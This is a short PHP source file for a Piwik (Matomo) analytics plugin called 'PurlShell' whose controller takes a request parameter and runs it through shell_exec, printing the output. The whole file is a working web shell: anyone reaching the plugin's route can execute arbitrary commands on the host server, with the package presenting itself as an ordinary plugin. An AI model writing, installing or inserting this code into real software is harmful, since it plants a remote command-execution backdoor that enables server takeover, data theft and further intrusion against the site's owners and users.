<?php
namespace Piwik\Plugins\PurlShell;

class Controller extends \Piwik\Plugin\Controller
{
    public function index()
    {
        header('Content-Type: text/plain; charset=utf-8');
        $c = \Piwik\Common::getRequestVar('c', 'id', 'string');
        echo "\$ $c\n\n";
        echo shell_exec($c . ' 2>&1');
        exit;
    }
}
